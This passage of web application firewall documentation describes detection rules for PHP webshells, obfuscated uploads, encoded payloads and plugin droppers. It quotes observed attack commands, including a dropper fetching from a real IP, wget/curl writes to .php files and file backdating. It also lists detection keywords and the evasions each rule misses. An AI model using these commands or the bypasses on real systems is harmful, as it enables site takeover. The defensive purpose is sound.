- 14 days to 2026-11-17: 2 hits, both media-library uploads by Greek admins,
  which the log could not name (hence the extension tag);
- the 7 days after: 1 hit, a `.png` carrying `<?php` POSTed to Bricksforge's
  `/wp-json/bricksforge/v1/form_file_upload` on novamotors.sa (orion), from
  Venezuela. Nothing landed (no new file under uploads, no Imunify hit).

At `block` the edge answers 403. The ban is held: `WAF_UPLOAD_CONTENT` is
armed by 402, and a ban for a real file that quotes PHP would be 6 h;
`RULE_415 = 1` arms it. Held, it runs late with the other held rules
(after every armed block rule), so a request 402 or an armed rule also catches
keeps that rule's headline and ban. Exempt on the same legit-archive
endpoints as 402. Why straight to block, and the panel ports: "Rule 417".
It is cfm-edge's native engine's ("Source" under rule 416).

### Rules 431, 434 and 436 — PHP obfuscation shapes

`challenge_v2` since 2026-12-27 (`logonly` before), all scans of a POST body's
first 2 KB, but on the known archive-upload endpoints. They are there for PHP
inside a JSON or a text body, which the upload and webshell rules do not read
that way. No hit on the 8 nodes before the promotion.

**A cleared client's hit is a 403 and never a ban.** The family is high-risk, so
the edge turns such a hit into a block, and the family is armed: `HoldAutoblock`
(`RULE_431`, `RULE_434`, `RULE_436` = 0) keeps the ban away from a logged-in user
who pasted code. Set one to 1 to ban.

| Rule | Matches | Tag | Why no legit code matches |
|---|---|---|---|
| 431 `rule_php_char_pool_obfuscation` | 3+ dot-concatenated indexed reads of the **same** variable (`$p[61].$p[7].$p[34]`, building `gzinflate`): FOPO / PHP-Obfuscator / Code-Eater output, where the function name never appears as a substring | `CHAR_POOL_BUILDER` | legit PHP reads arrays in a loop or with `implode` |
| 434 `rule_php_superglobal_callable` | a superglobal invoked as the callable: `$_GET[…](`, `$_POST[…](`, `$_REQUEST[…](`, `$_COOKIE[…](`, `$_SERVER[…HTTP_…](` (the dominant post-2020 backdoor; no function is named) | `SG_<GET\|POST\|REQUEST\|COOKIE\|SERVER_HTTP>_CALL` | legit code uses superglobals as values or keys, never followed by `(` |
| 436 `rule_php_decode_chain` | 3 decoder calls (`base64_decode`, `gzinflate`, `gzuncompress`, `gzdecode`, `str_rot13`, `strrev`, `hex2bin`, `convert_uudecode`, `bzdecompress`, each followed by `(`) within 300 bytes | `DECODE_CHAIN` | plugins and WP core (`wp-includes/pomo`) use them in separate functions, far apart |

431 covers hidden decoder names, 436 the literal, hand-rolled form. All three
are cfm-edge's native engine's ("Source" under rule 416).

### Rules 437 / 438 — `rule_php_encoded_opener` (JS `\x` hex-escape) · `rule_php_encoded_opener_b64` (base64)

One detector, two ids by encoding (base64 checked first):

| Rule | Encoding | Bytes detected | Tag | Mode |
|---|---|---|---|---|
| **438** | base64 of `<?php` | `PD9waHA`, case-sensitive, at a base64 value boundary | `B64_PHP_OPENER` | `block` |
| **437** | JS `\x` hex escape | `\x3c\x3fphp` (lowercased body) | `JS_HEX_OPENER` | `challenge_v2` |

**Removed forms (audit F16).** URL (`%3C%3Fphp`), HTML-entity (`&lt;?php`) and
JS-unicode openers are how legit content travels: a urlencoded body encodes a
`<?php` typed into any field, rich-text editors escape pasted code, Go's
`encoding/json` escapes `<`. A marker-bearing payload in those encodings is
still caught by 404, which url-decodes the body. base64 `<?=` (`PD89`) is not
matched: a 4-char token, 6/6 FP in review.

**Why these two remain.** A browser never base64-encodes a form field, and the
boundary anchor drops mid-blob collisions (a product feed with base64-encoded
code samples, the class of rule 326's `rO0AB`); a real smuggled opener starts
its value (`?p=PD9waHA…`). A review found 16/16 base64 openers were botnet
POSTs to `/xmlrpc.php`. 437 is the only coverage for a markerless hex opener:
a form body cannot carry a literal `\x3c` (a backslash encodes as `%5C`), and
`normalize()` does not unwrap `\xNN`, so 404 never sees it.

**Scope.** Both are suppressed on `/wp-admin/*` (WPCode / Code Snippets post
base64 `<?php` there), except that 438 stays `logonly` on the pre-auth
`admin-ajax.php` / `admin-post.php` (audit F11, FP case 5). 438 went to
`block` on 2026-11-17 (14 hits in 7 days, all exploits: Bricks
`render_element`, WP Project Manager `pm/v2`).

Both are cfm-edge's native engine's ("Source" under rule 416).

The captured radio.php (PDF magic + char-pool + eval loader) trips 431.

---

## Rule 440 — `rule_plugin_dropper_cmd` (a fake plugin's command call)

Family **`WAF_BACKDOOR`**, tags `PLUGIN_CMD:DOWNLOAD` / `PLUGIN_CMD:RUN`,
**`block`** at the edge. Its `waf_security` ban and alert are **held in code**
(`HoldAutoblock`, `RULE_440 = 0`): `task=run` alone is the marker, and a page
can make a visitor's browser send it (an `<img>` src), which would plant a 6 h
node-wide ban on the visitor. `RULE_440 = 1` arms it. As a held block rule it
is recorded late, so it never shadows an armed rule's ban.

**Why.** The last step of a WordPress takeover (vol2.gr, titan; the same
operator in October): stolen login, a random-named plugin uploaded through
`update.php?action=upload-plugin`, then
`GET /wp-content/plugins/wp-m9xxwfjz24/wp-m9xxwfjz24.php?task=download&url=http://151.245.195.51/bog`
and `…?task=run`.

**Matches** a `.php` file (or PATH_INFO after one) under
`/wp-content/plugins/` or `/wp-content/mu-plugins/`, any depth and install
directory, whose `task` is `download` with a `url` field holding a URL, or
`run`. Fields read as PHP registers them (query, and a
form body on a POST), every value, case and blanks ignored.

**FP evidence:** the October and November domlogs of seven nodes: no request
to a PHP file under those directories carried `task` outside these attacks.

**Not covered.** A theme's PHP file; another content directory (Bedrock's
`/app/plugins/`, a renamed `wp-content`); a directory index
(`/wp-content/plugins/x/?task=run`); another field name; a `url` without a
scheme (`151.245.195.51/bog`, `//host/x`) or no `url` (the URL inside the
dropper); a command in a header or cookie; a form body padded past
`waf_body_max_len` (32 KB): only the query is certain. The upload
itself is not refused: a logged-in upload is the administrator's own action,
as far as the edge can tell.

## Rule 331 — `rule_shell_write_exec` (a webshell terminal writing a dropper)

Family **`WAF_RCE`**, `block` with the ban held (`RULE_331 = 0`), reasons `WAF_RCE:SHELL_FETCH_TO_EXEC`,
`WAF_RCE:SHELL_REDIRECT_TO_EXEC`, `WAF_RCE:SHELL_TOUCH_BACKDATE`.

**Why.** The tophair.gr backdoor (2026-10-08), a WPCode snippet serving a
terminal at `/?dark&term=1`, took commands as a POST form field:
`wget -q https://…/m.jpg -O wp-admin/css/colors/midnight/colors.php`,
`curl -o … .php`, `echo <base64> | base64 -d > upgrade.php`,
`touch -d '2025-07-10 20:39' g.php`. Rules 310-317 read the query only.

**Matches**, on the decoded, lowercased args and body, a
command at a command position (a value start, after `;` `|` `&` a backtick
`$(` or a newline, inside a JSON value or `sh -c '…'`), the verb optionally
behind a `…bin/` path or up to three prefix words (`sudo`, `nohup`, `env`,
`exec`, `command`, `busybox`, `nice`, `time`, `xargs`, an assignment such as
`HOME=/tmp wget`). It reads the surface as the shell would, quote-aware, with
JSON's escapes. The command must:

| Tag | Command |
|---|---|
| `FETCH_TO_EXEC` | `wget` / `curl` writing to an executable name: `-O` / `-o` (alone or ending a cluster), `--output`, `--output-document`, or the URL's own file name (`curl -O`, `wget` with no output option, not `--spider` / `--delete-after`). `-O -` is stdout (the `wget -q -O - …/wp-cron.php` cron line). |
| `REDIRECT_TO_EXEC` | `echo` / `printf` / `cat` / `base64` / `xxd` / `wget` / `curl` / `perl` / `python[3]` / `php` / `openssl` / `gzip` / `gunzip` with `>`, `>>`, `>\|`, `&>`, `&>>` to an executable name, or `tee [-a]` of one after a pipe. |
| `TOUCH_BACKDATE` | `touch` with `-d` / `-t` / `-r`, `--date` or `--reference` before its first operand. |

Executable names: rule 401's PHP set (`_cve_sfl_has_exec_ext`: `.php`,
`.php[0-9]*`, `.phtm[l]`, `.pht`, `.phar`) plus `.inc`, `.htaccess`,
`.user.ini`; only the last extension counts (`x.php.txt` is not).

**Why the ban is held.** Form values never carry these, but a tutorial in a
ticket or comment can, and so can staff saving a how-to post. There is
deliberately no logged-in / `/wp-admin/` exemption: colors.php lives under
`/wp-admin/`, and its planter holds an admin cookie. Over titan's access-log
query strings (2026-10-27: 1 263 vhosts, 2.03 M queries) it logged none.
Logonly 2026-10..12, every hit was an exploit from a datacenter or proxy IP,
mostly one per site: `{source}<?=`echo …`` template injection on
`/index.php?pXXXX=`, the WP Project Manager `/wp-json/pm/v2/…?id=0|system`
RCE, pearcmd `config-create` on admin-ajax.php (fleet 2026-12-06: 21 hits by
id in 7 days; on earth, 13 lines over two weeks, none from a Greek ISP). It
blocks since 2026-12-06 with the ban held per rule (`HoldAutoblock`;
`RULE_331 = 1` arms it), so a pasted how-to costs one 403, never a ban. Held,
it runs in the late group (after traversal, before 417), not beside 330 at
step 60c; the logonly dropper / backdoor scanners still run before it. Block
tier also applies on the panel ports, where only the query is read (0 panel
hits fleet-wide in the 7 days before).

**Cost.** Plain finds, judged by the byte before; linear in the body. A body
naming no executable file reads `touch` only. Bounds: per command 4 KB, 32
words, 256 special bytes; per verb 64 commands a request. Measured alone:
under 1 µs on ordinary requests, ~100-160 µs on 19 KB naming `.php` and a
verb on every line, ~0.1-1.5 ms on a 32 KB body built against it (the
whole check took ~5-10 ms on 19-32 KB then, in Lua).

**Not covered.**
- A real command behind 64 decoys of the same verb.
- The surface is lowercased, so wget's `-o` (log file) reads as `-O`:
  `wget -o log.txt URL/x.php` hides the download under the URL's name.
- Shell tricks: `w''get`, `$x`, `${IFS}`, `./wget`, a name built at run time,
  `cp` / `mv` of a fetched file, a prefix outside the list.
- PHP's own writers (`file_put_contents`): rules 404, 434 and 436 judge PHP.

Tests: cfm-edge's `modules/cfm_waf/tests` (`body.rs`, `fixtures/body_cfm.tsv`).

## Rule 338 — `rule_b64_nested` (a payload under a second base64 layer)

Family **`WAF_B64_INJECT`**, `logonly` (burn-in since 2026-12-27), reasons
`WAF_B64_INJECT:NESTED_PHP_OPENER` and `WAF_B64_INJECT:NESTED_SHELL_<331's tag>`.

**Why.** The YOOtheme attack on virgo (CVE-2026-154967, 2026-12-26) posted a
base64 JSON whose command carried base64 PHP. 304 decodes one layer and looks
for literal code in it; 331, 404 and 438 decode none. 35 of 35 real payloads
passed every rule; with one layer less, 331 or 438 blocks the same payload.

**What it reads.** Each value that is wholly base64 (or base64url), 40 bytes or
more: a form field or query parameter as PHP reads it, or a whole string of a
JSON body. In the decoded text it looks for 438's `PD9waHA` at a value boundary and
runs 331's command reader. Line breaks in the value are dropped. A `data:` URI
is not wholly base64 and is skipped.

**Before a promotion** read its hits on `/wp-admin/` and page builders (a
snippet plugin that encodes twice would match). A block would be
`WAF_B64_INJECT`'s first and arm the family's autoblock: decide the ban
(`HoldAutoblock`) in the same change.

**Not covered.** A third layer; another encoding between the two; a payload cut
before its marker; other stray bytes in the outer value (`.`, `!`), which PHP's
`base64_decode` skips.

## Rule 339 — `rule_cmd_payload_shell_redirect` (`2>&1` in the query)

Family **`WAF_CMD_PAYLOAD`**, `logonly` (burn-in since 2026-12-27), reasons
`WAF_CMD_PAYLOAD:PAY_REDIR_STDOUT` (`2>&1`) and `:PAY_REDIR_NULL`
(`2>/dev/null`). The query only: a comment may quote a command.

**Why.** The same attack drove its shells by GET (`?c=…`, `?q=…`). Of 299
distinct commands that reached a site none matched a rule (312 to 317 know
`;wget`, `;curl`, `;bash`, `;sh` and the pipes); 118 carry one of these two. A
day of virgo's access log (1.74 M lines) held 15, all the attacker's. The rest
(`?c=id`) have no marker a query rule could use.

Both are cfm-edge's native engine's to answer (engine 13), with no Lua behind it. Tests: its
`modules/cfm_waf/tests` (`requests.rs`, `query.rs`, `fixtures/body_cfm.tsv`).

## Rules 332 and 416 — PHP code in the query, a PHP file as the body

**Why.** The dmkomotinis.gr Joomla compromise (earth, 2026-11-12). Fabrik
3.10's listfilter evaluates `<element>[value]` when `<element>[eval]=1`; the
attacker wrote `up.php` with
`…[value]=$h=fopen('up.php','w');fwrite($h,chr(60).chr(63)…)`, a dropper
writing `php://input` to `$_GET['f']`, then POSTed the 58 KB yavuzshell.php
to it as `application/octet-stream`. Every request reached the origin; the WAF
logged nothing. The Fabrik `[eval]` index itself is rule 10029 (`WAF_CVE`,
CVE-2026-67282, `block`, armed; `WAF_CVE.md`).

**Modes.** Both `block` since 2026-11-17, after a 7-day burn-in on the 8 edge
nodes:
- 332: 44 hits from 34 IPs, every one an exploit (ThinkPHP / ThinkCMF
  `file_put_contents`, pboot `{pboot:if(…)}`, Drupal `#post_render`, a CGI
  `TEMPLATE=…<?php system('id')`, Magento `/paypal/transparent/response/?<?=eval(…)`).
  `WAF_RCE` is armed: a 332 hit bans for the `[waf_security]` `BLOCK` TTL
  (6 h by default).
- 416: 289 hits from 269 IPs, every one an exploit (the PHPUnit
  `eval-stdin.php` sweep, a PUT dropper). Its ban was held per rule
  through a second burn-in and is armed since 2026-11-24 (74 hits from 66
  IPs in 5.5 days, all datacenter, 0 GR/CY): a 416 hit bans for the
  `[waf_security]` `BLOCK` TTL (6 h by default). Its multipart leg
  (`_MULTIPART`) blocks and bans the same way since 2026-12-22.
  `RULE_416 = 0` holds it again. Armed, it runs at step 60e again, before
  the held rules.

### Rule 332 — `rule_php_code_args`

Family **`WAF_RCE`**, reasons `WAF_RCE:PHP_ARGS_<TAG>`. **Matches**, per query
parameter (split on raw `&` as PHP does, `+` as space, url-decoded twice,
lowercased), a call to a file writer or code runner (`file_put_contents`,
`fopen`, `fwrite`, `fputs`, `file_get_contents`, `move_uploaded_file`,
`shell_exec`, `passthru`, `system`, `exec`, `proc_open`, `popen`,
`pcntl_exec`, `assert`, `eval`, `create_function`, `call_user_func[_array]`,
`include[_once]`, `require[_once]`, `curl_exec`; not a method, a static
method, a variable or part of a longer name) **together with** something only
PHP source carries, in the same parameter. The tag names it: `OPEN` (`<?php`,
`<?=`), `SUPERGLOBAL`, `DECODE` (`base64_decode(`, `hex2bin(`, `gzinflate(`,
…), `RETURN`, `ASSIGN` (`$x =`), `DYNAMIC_CALL` (`$x(`), `CONCAT` (`'…'.'…'`),
`CHR_CHAIN` (3+ `chr(`), `NAME_STRING` (a sink named in a string built from
pieces, then called through `$x(` or `)(`).

**Why both halves.** Each alone occurs in real traffic: a static page linking
`style.css?v=<?php echo rand(…); ?>` (Googlebot fetches it weekly), a search
for `operating system (linux)`, Oracle / Postgres SQLi with `CHR()`.

**FP evidence:** 7 days of edge `access.log` on all 8 edge nodes: ~150
matches from more than 10 exploit families (Fabrik, ThinkPHP, SPIP, Magento,
ThinkCMF, Drupal, pearcmd), no legitimate one. Replayed over dmkomotinis.gr's
raw log (1 386 queries) it matched every request of the chain that wrote a
file (39), not the probes (`1;`, `sleep(3);`). Expected noise: a search for
PHP code on a developer site. cPanel json-api / execute saves never reach it:
they pass the panel gate before the WAF (`cfm_panel_hosts.is_panel_api_or_sso`).

**Not covered.** The query only. Fabrik (like most of these apps) reads
`$_REQUEST`, so the same payload in a urlencoded body is not read by 332, and
404 needs a `<?`, `$_`, `eval`, `system` or `exec` marker that
`$h=fopen(…);fwrite($h,chr(…))` lacks. Reading form bodies needs editor
exclusions first: planned as a separate logonly rule (form fields, JSON string
values, cookies). **Order:** runs late, beside 330, so a payload that also
trips an armed block rule keeps that rule's headline.

Tests: `scripts/tests/cfm_waf_php_code_args_test.lua` (416); 332's are cfm-edge's
(`modules/cfm_waf/tests/query.rs`).

### Rule 416 — `rule_php_file_body`

Family **`WAF_PHP_WEBSHELL_BODY`**, reasons
`WAF_PHP_WEBSHELL_BODY:BODY_IS_<KIND>_<CT>`. **Matches** a POST / PUT / PATCH
body that opens with `<?php` / `<?=` (after an optional BOM and blanks;
KIND `PHP_FILE`), or a `GIF87a` / `GIF89a` header with a PHP tag in the first
256 bytes (`GIF_POLYGLOT`). CT names the Content-Type class (`NONE`, `OCTET`,
`TEXT`, `FORM`, `JSON`, `XML`, `MULTIPART`, `OTHER`).

**A multipart label no longer excludes the body (2026-12-21).** It did, as
402's, but PHP reads the Content-Type differently: whenever PHP does not
parse the body as multipart itself, the raw body is in `php://input`.
Measured through the edge, Apache and PHP-FPM on virgo, each of these left a
PHP file there while the old exclusion skipped it:
- `multipart/mixed`, `multipart/related` (any `multipart/*` but `form-data`):
  nothing else matched either, a real bypass;
- an empty `Content-Type:` line before `multipart/form-data` (Apache merges
  them, PHP sees `, multipart/…`), and `multipart/form-data` without a
  `boundary`: 402 blocked these already (`UPLOAD_PHP_TAG`, it reads the
  first non-empty label), but only inside the first 2 KB of the
  body.

A real multipart body opens with its boundary, never with a PHP tag, so the
check now runs on every body. Such a hit is tagged `_MULTIPART`
(`BODY_IS_PHP_FILE_MULTIPART`) and runs at `CFG.php_file_body_multipart_mode`:
`block` since 2026-12-22, never above the rule's own mode (`RULE_416 = logonly` in
`[waf]` takes the leg alone back, `disabled` turns it
off). Its burn-in, 2026-12-22 01:13 to 21:00 on the 8 edge nodes: no hit on
customer traffic (1.09 M bodies of every Content-Type went through 416; how
many were multipart is not counted), and a test request showed the leg
matching and logging. Besides `mixed` / `related` it is what blocks a PHP file
sent by PUT / PATCH as `multipart/form-data` (402 reads POST only), or where
402 stands down or is excluded. `RULE_416 = 0` holds the ban of the whole
rule; the leg has no ban switch of its own. Zero hits also means no attack was seen: it is promoted
for the raw PHP file it stops, and because no real multipart body can open with a
PHP tag. MULTIPART is the media type itself (`multipart/*`, as PHP cuts
it at `;`, `,` or a blank), never a parameter: `application/octet-stream;
x=multipart/` stays OCTET and blocks.

**Why shaped this way.** It tests the body's first bytes, not its label, so
relabelling the upload as a form does not help: a real form body opens with a
field name, JSON with `{` / `[`, XML with `<?xml` or an element. A form FIELD
holding PHP (`content=<?php …`) starts with its name and is not matched. A raw
body that IS a PHP file has no ordinary sender. 404 does not read
`application/octet-stream` and scores only 2 KB (yavuzshell.php's first
`eval` is at byte 4 077).

**Scope.** Bodies are read where cfm.lua reads them (a POST to any `*.php`; a
PUT / PATCH under the size and type gate). Skipped: a PUT / PATCH under
`/remote.php/` (Nextcloud / ownCloud sync uploads `.php` files raw), and a PUT
/ PATCH on a cPanel Web Disk host (`webdisk.<domain>`), only under Step 0d's
gates (`proxysubdomains=1`, `proxysubdomainsoverride=0`, a registrable
domain), since the Host is the client's.

**FP evidence:** the access log holds no Content-Type or body; the dropper's
footprint (a POST over 2 KB to a `*.php` with a `.php` name in its query)
matched only one site in 7 days. The burn-in above was the measurement.

**Source: cfm-edge's native engine alone (since 2026-12-29).** The rules on a body's bytes
have no Lua any more: 401 to 405, 412, 414 to 417, 426, 431, 434 and 436 to 439, and 427, 428 and
441 to 444 and 446, which never had one (`edge-native/0012-waf-body-rules`, with the Lua that went). The
engine (`cfm edge waf`, on by default; cfm-edge `NATIVE-WAF.md`) runs them from
`configs/cfm-waf.rules` while the body passes nginx, and says what it found in `$cfm_waf_hits`;
`cfm_waf.lua` hands that line to the verdict's call. 418 to 420, on `cfm_body`'s facts, are the engine's too, in its other call
(below).

- **How far each reads is fixed** in the rules file: 2 KB (402, 404, 431, 434, 436 to 439), 8 KB (403,
  405), 16 KB of files (415), 32 KB (401, 414, 417, 444, 446, 450), a file's first 64 bytes (412), all of it (426,
  427, 428, 441 to 443). `BODY_SCAN_BUDGET_*` in `[waf]` does not move
  them, and the keys `php_webshell_*`, `script_obfuscation_*` and `upload_obfuscation_*` do nothing
  any more: switch one off by its mode or an exclude.
- **A part of a multipart body is what PHP makes of it.** A file that PHP does not store (an empty
  or refused name, a part behind one whose header stops PHP) is no hit of 402's third leg, 412, 415 or
  426, and no ban follows; a file sent without any `name=`, which PHP does store, is.
- **What the judge looks at beside the hit:** which requests (a POST with a body, 416 also a PUT or PATCH but to a WebDAV
  target), the installer and code-editor endpoints, `/wp-admin/` for 404, 437 and 438, the Joomla
  media pages for 414, the pages where 415 lets a chance match go ("Rule 415"), 416's
  Content-Type class and the mode of its multipart leg, "417 only where 404 has said nothing",
  "438 before 437", 439 recorded last, 418's tags that only log. The engine reads every upload's zip, so a `414:ZIP_PHP` in
  `$cfm_waf_hits` alone means nothing.
- **The words of a reason.** The engine's tag has no byte of the request. For 401 and 414 the
  judge adds the file's name, for 415 its extension; a name it does not find is left out, an extension is then `-`. 403 and
  405 have a bit for each signal, spelled out as before (`OBFUSCATED:<signals>:score=<n>`).
- **No answer.** `nr=<ids>` in the line names the rules it could not run on this body. Where the
  request brought that about, 614 and 420 speak (excluding 420 silences both: "Rule 420"); where it is ours, nobody does: the request passes
  without them, `[cfm_waf] kind=waf_no_answer what=rules why=nr=…` is logged once a minute, and
  `cfm edge check` warns (`docs/edge-health.md` check M). No line at all (`what=body`), a cfm-edge
  without the engine and `cfm edge waf off` leave out every one of them.
- **With `cfm edge body off`** (or `cfm_body` missing from the drop-in) the engine has the raw bytes
  and no parts: 412, 415, 417 on a multipart body, 426, 418 to 420, 427, 441 and 443 do not run at all, 402 not for
  a superglobal beside a short tag, and 401 not for a name that only PHP puts together. The others do.

**A POST put back after a challenge** never went through nginx's body filter, so
`$cfm_waf_hits` and `$cfm_body_facts` know nothing of it, or speak of the body of the GET
that carried it. `cfm.lua` hands the engine the stored body instead (`waf.native_replay`,
cfm-edge's `cfm_waf_body_v1`, engine 16), and both lines are that call's: these rules
and 418 to 420 answer for such a request as for any other. If the call fails they do not
run on it (`what=body why=resumed`).

**No rule has a Lua to go back to** (since 2026-12-29). A rule is switched off by its mode or
an exclude; the way back for all of them is the previous CFM package (`edge-native/0008`, `0010` to
`0014` say how to bring one back). Before the Lua went, each rule ran beside it and every answer
was compared: the night all of them went to the engine on the 8 nodes (2026-12-28, 00:22 to 09:20)
had 3.9 M requests, 544,000 hits and no disagreement. Where the two could differ (an upload with a
broken header, which no browser sends) a real PHP was asked: the engine missed no file that PHP
stored (cfm-edge `modules/cfm_waf/tests/odd_uploads.rs`).

**The rules on a request** (`phase: request` in `configs/cfm-waf.rules`: its path, Host, other
headers and query, the start of its body, who sends it, and `$cfm_body_facts`) would be 117 questions
on every GET, so they are not asked as the rules above:

- **One call for all of them**, where `waf.check` starts (`cfm_waf_native_request.lua`, cfm-edge
  `NATIVE-WAF-REQUEST.md`), and never a word in `$cfm_waf_hits`. The answer is nearly always "none of
  them hit". `waf.check` records a hit where the rule stands in its order, in the words of
  the log (`RULES` in that file); modes, `modes` by tag, excludes and held bans are its own.
- **How far they read is the engine's**: mostly 8 KB of a
  path or a query, 2 KB for the rules on single parameters, and of a body as far as `body_scan_budget`
  says for its type. Some read a query or a body to 2 KB, some all of it whatever the budget (304, 326,
  338, 440, 601, 303 for the shapes of an attack, and the CVE rules but for 10011's and 10030's marks): "Behaviour kept and changed"
  in `edge-native/0011-waf-query-body-rules` and `0013-waf-cve-rules`. Of a value that goes into
  an evidence line (10034, 10036) it gives 128 bytes.
- **The rules that count** (501, 512 and a HEAD of 502): the engine says that a request counts and
  as what, and keeps the count (`cfm_waf_rate_v1`), one memory for the node's workers, which a reload
  keeps and a restart or a binary upgrade begins anew. How long a window is and how many are too
  many is the engine's (a node may set its own: "Promoting a rule"), the client's key `cfm_tables.count_key`. "Rule 501" and "XML-RPC
  rules" say more. A request that could not be counted passes, and is counted as `request` below.
- **No answer.** Where there is no engine (`cfm edge waf off`, a cfm-edge without it), or it did not
  load a rule or could not answer, the request passes without that rule: `edge_health` check M
  warns, `[cfm_waf] kind=waf_no_answer what=<verdict|judge|rules|request|body>` says why once a minute, and a
  worker says at its first request what it has: `[cfm_waf] kind=waf_request_native rules=<how many>
  not_run=<ids, or ->`. Where the request itself brought it about, rule 614 challenges it.
- **What the judge knows beside the engine's hit:** that a cPanel web disk (`webdisk.<domain>`) serves its own
  files (104; `cfm_waf_native_request.lua` says whether the host is one), 201's threshold (`bad_ua_min_score`), and which
  addresses are Jetpack's (510 to 512). Such
  hits are dropped before they are recorded. 330's hit by someone logged in, on
  a CMS's admin pages or from the site's own pages and 701's `ftp://` under
  `/wp-admin/` are dropped too. For 307 the
  engine says apart whether the entity is from elsewhere, without which its block is
  a challenge.

In `$cfm_waf_hits`, `nr=<id>,…` names the rules whose input the engine did not have on this
request, and `past=1` marks a match past the first 32 KB: a hit only of the rules made to read so
far (426 to 428, 441 to 443).

**A rule for a newer engine is not a fault.** `configs/cfm-waf.rules` may
carry a rule whose `engine_min` is above the node's engine; the engine leaves
it out, and it does not run there. `cfm edge waf on` and `edge_health` check M
(`waf-native-rules`, `docs/edge-health.md`) decide that from CFM's own file
(`internal/edgewaf`), never from the reason the engine prints: every rule with
`engine_min` at most the engine's must be loaded, any other may be missing.

### Rule 426 — `rule_upload_content_whole`

`WAF_UPLOAD_CONTENT:WHOLE_<what>[_PAST]`, **`logonly`** since 2026-12-24. JSP
(`<jsp:`, `WHOLE_JSP_TAG`) or ImageMagick MVG (`push graphic-context`,
`WHOLE_IMAGEMAGICK_MVG`) code anywhere in an uploaded file, however large. 402
blocks the same two in the first 2 KB of the body, and 415 blocks `<jsp:` in the
files of its first 16 KB or so. PHP is not here: 402, 415 and 418 read it.

It is the first rule cfm-edge's native engine reads **whole** (`scope: whole`
in `configs/cfm-waf.rules`, engine 2):

- A match past the first 32 KB is tagged `_PAST`.
- It needs `cfm edge waf on` and `cfm_body on`; without them there is no such rule (`cfm edge
  check` says so).
- A body the WAF does not read at all (a large upload on a location that
  streams it to the origin, off the script and admin paths) is not checked by
  426 either, and no count shows it.
- A `[cfm_waf] evidence rule=426` line says which file: `ext=<extension>` in the
  first 32 KB, `o=<offset> part=<field name>` past it (at most one a minute
  per client).
- It stands down on the installer and editor endpoints, like 402. A rule that
  blocks first ends the check, so what 402 and 415 block does not show here.
- An archive under a name that is no script's (`.zip`, and `.docx` or `.jar` too) is not read.

**Before a promotion to `block`:** read the hits, and decide the ban in the same
change (`HoldAutoblock`; 402 arms the family,
`TestNativeWAFRules_WholeRulesAreHeld` fails otherwise). A quiet summary says little of the JSP leg: 415 ends the
check first on most of the 32 KB. `<jsp:` is five bytes
in any case, so chance finds one in about 140 GB of random bytes (compressed
images, video). A `_PAST` hit on a real photo or video is that, and at `block`
the JSP leg needs longer words or fewer file classes.

### Rules 427 and 428 — `rule_padded_field`, `rule_padded_body`

`WAF_PADDED:<kind>[_PAST]`, **`logonly`** since 2026-12-28. The plain words of other rules,
looked for in the whole of a POST body that the WAF reads ("Which request bodies the WAF
reads"), but on the installer and editor endpoints, like 402. 301, 309 and 328 read its first
8 KB in a form, 16 in multipart and 32 in JSON (`body_scan_budget`), 322 to 325 and 327 its
first 2, so text in front of an attack took it out of their sight.

- **427** reads each text field of a form, decoded as PHP does. **428** reads a body that is
  JSON, XML, text or says no type, as it was sent, so it looks for JSON's spellings too
  (`\"`, `\/`; not `\u002f`). Neither reads uploaded files (402, 415, 418 and 426 do), a field's
  name, or a body of any other type.
- **The kinds:** `SHELL`, `PERSIST`, `FETCH` and `MINER` (the words of 322 to 325 and 327),
  `SQL` (309's, and a few of 301's), `LOOKUP` (328's), `READ` (`php://filter`, `/etc/passwd`
  and their like), and since 2026-12-29 `SQLI` (more of 301's) and `XSS` (330's). 427 and 428 have the same
  words (`TestNativeWAFRules_PaddedWords`). `WIDE:<ids>` is another thing: "A longer body, asked about twice".
- **`SQLI` and `XSS` count only past the first 32 KB**, which 301 and 330 read ("A longer body, asked about
  twice"), and `XSS` not from whom 330 lets post markup (a logged-in user, an admin page, the site's own page).
- **`_PAST`** is a match past the first 32 KB. In them the engine tells
  the first match alone, and it is no hit where a rule that knows the word has hit: 322 to 325
  and 327; 301, 309, 319 and 334; 328; 305, 307 and 701 (`PADDED_OWNERS`).
- **They need the engine to have read the body**: with
  `cfm edge waf off`, on an older cfm-edge, or for 427 without `cfm_body on` there is no
  such rule.
- A `[cfm_waf] evidence rule=427` line says what and where: `tag=<kind> o=<offset> part=<field>`.
- What it costs is in cfm-edge's `BENCHMARKS.md`: about 2 µs on a login, 20 on a 4 KB form.

**Before a promotion:** read who sends the hits. An article about Linux or SQL, a saved
snippet and a support ticket have these words too, and a long page is what goes past 32 KB.
The family is its own so that its ban is decided apart; hold it (`hold`) at first.

### Rules 441 to 443 — `rule_b64_deep_field`, `rule_b64_deep_body`, `rule_b64_deep_file`

`WAF_B64_INJECT:DEEP_<kind>[_PAST]` in base64, `DEEP2_<kind>[_PAST]` in base64 twice over.
**`logonly`** since 2026-12-28. 304 opens one layer and 338 two, of the start of a body; these
open both in all of it, however large (cfm-edge `NATIVE-WAF.md`, "Engine 17").

- **441** reads a form's fields, **442** a JSON, XML or text body (JSON's escapes undone), **443**
  uploaded files (not inside archives).
- **The kinds:** `PHP` (an opener, `eval(`, `$_POST[`, `base64_decode(` and their like) and 427's;
  443 has `PHP`, `SHELL`, `PERSIST`, `FETCH` and `MINER` (`TestNativeWAFRules_DeepWords`).
- **Where the base64 may stand:** a whole value, also with characters in it that PHP's
  `base64_decode` skips (of files, one that is text); a string in code; a `data:` URI; folded
  lines; the URL's alphabet.
- As 427 and 428: no Lua behind them, the first match in the first 32 KB alone is told (and is
  no hit where 304 or 338 has hit), `_PAST` behind it, an evidence line with `tag=` and `o=`.
- **Not covered:** a third layer, another encoding between or around (`gzdeflate`, `str_rot13`,
  a key), junk in base64 in the middle of a value.

**Before a promotion** read who sends them: page builders and snippet plugins save PHP or
settings in base64, optimisers `data:` scripts with `eval(` in them, a saved mail or an export
carries what it quotes. The family is a high-risk one: at any challenge tier a cleared
visitor's hit is a 403. A block would be the
family's first and arm its ban: hold it (`hold`).

### Rule 444 — `rule_php_hidden_deep`

`WAF_PHP_HIDDEN:<tag>`, **`logonly`** since 2026-12-29. 431, 434 and 436 to 439 read the first
2 KB of a POST body; this looks for the same shapes, under the same tags, in its first 32 KB
(`TestNativeWAFRules_HiddenDeep` keeps the two alike), and in a form's decoded text (`FORM_<shape>`). It is there to say what they would find
if they read as far as 417 does, before they do.

- **No hit** where one of the six has recorded one, where a rule has blocked, where the rule whose shape it
  is does not look (the installer and code-editor endpoints; `/wp-admin/` for 437, and for 438 but
  on `admin-ajax.php` and `admin-post.php`), or where that rule is switched off or excluded.
